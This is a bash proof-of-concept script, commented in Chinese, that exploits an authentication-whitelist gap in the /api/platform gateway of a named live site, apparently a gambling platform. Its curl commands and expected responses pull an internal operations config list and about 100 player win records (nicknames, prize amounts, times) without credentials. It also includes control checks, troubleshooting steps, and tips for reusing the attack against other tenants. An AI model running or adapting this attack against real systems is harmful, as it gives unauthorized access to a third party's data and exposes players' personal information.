#!/usr/bin/env bash
# 9ytg19.com 同后端 /api/platform 鉴权白名单漏网 PoC（免登录可读）
#
# 原理：/api/platform Java 网关的登录拦截是「路径前缀白名单」而非逐端点校验，
#       拦截器先于路由生效（不存在路径也回 82B 未登录提示）。
#       白名单未覆盖的两个 GET 端点直接落到业务层返回真实业务数据；
#       同前缀其余 163 个 action 一律被 82B {"code":4001,"message":"您尚未登錄，請先登入"} 拦截。
#
# 前置：零凭据（无 Cookie / Token / 签名头 / 账号）。
# 目标：主站 9ytg19.com 302 落点 h5.9yyl9.com（tenant=1082 同后端）。
#       其它租户复用时：先跟随主站 302 拿真实前端域，再对同前缀 /api/platform 打。
# 时间线：2026-11-09 实测有效（本机 Windows + Git Bash curl，--max-time 12，UA=Chrome/130）。

UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36"
BASE="https://h5.9yyl9.com/api/platform"

# 0) 阴性对照（必做）：不存在路径也返回 82B 未登录提示
#    → 证明拦截器先于路由生效，后续步骤的 200+真实数据是真实路由穿透，不是 SPA/兜底伪响应
curl -sk "$BASE/nonexist123" -A "$UA"
# 期望：HTTP 200 / 82B {"code":4001,"data":{},"message":"您尚未登錄，請先登入","status":"fail"}

# 0b) 白名单外端点对照：仍被 82B 拦 → 证明不是全局开放
curl -sk "$BASE/finance/payment/v2.0/list" -A "$UA"
# 期望：同 82B

# 1) 运营端接口匿名可读（内部测试/运营配置项泄露）
#    判据：HTTP 200，code=200，data.list 含真实配置记录（典型 405B）
curl -sk "$BASE/manager/operation/endorsementList" -A "$UA"
# 期望：{"code":200,"message":"success","status":"success","data":{"total":0,"list":[
#   {"type":-9,"name":"qa140954-test","sort":0,"model_list":[{"id":999999991,"content":"qa140954-test",
#    "link_type":1,"link":"https://example.com/i140954","icon":"",
#    "created_at":"2026-11-06T20:16:11.000+00:00","updated_at":"2026-11-06T20:16:11.000+00:00"}]}],"meta":null}}
# 注意：/manager 命名空间其它端点 POST 仍被 82B 拦 → 白名单只漏了这个 GET。

# 2) 玩家中奖记录匿名可读（昵称/中奖金额/时间，个人信息泄露，实测 100 条）
#    判据：HTTP 200，data.list 长度 100（典型 33599B）
curl -sk "$BASE/user/home/game/winRecords" -A "$UA"
# 期望首条形如：{"game":"钢铁侠2","player":"<玩家昵称>","time":1794203396,"prize":16019.97,"avatar":"/default/7.png",...}

# 3) 方法/参数矩阵（收敛结论）：
#    GET + page/size/type/status/tenant 参数 → 返回体不变（未扩大泄露）
#    POST → 89B {"code":500,"message":"Request method 'POST' is not supported"} → 仅 GET 可达
curl -sk -X POST "$BASE/manager/operation/endorsementList" -A "$UA"

# 失败时的常见原因：
# - 回 82B 尚未登錄：该租户已修补白名单，或路径前缀不同（先跟随主站 302 拿真实落点域再打）
# - 404 / 非 JSON：打错域名，主站 302 落点才是同后端 /api/platform 入口
# - 200 有数据但疑似伪响应：必须先跑步骤 0 的 nonexist 对照，82B 基线成立才算真穿透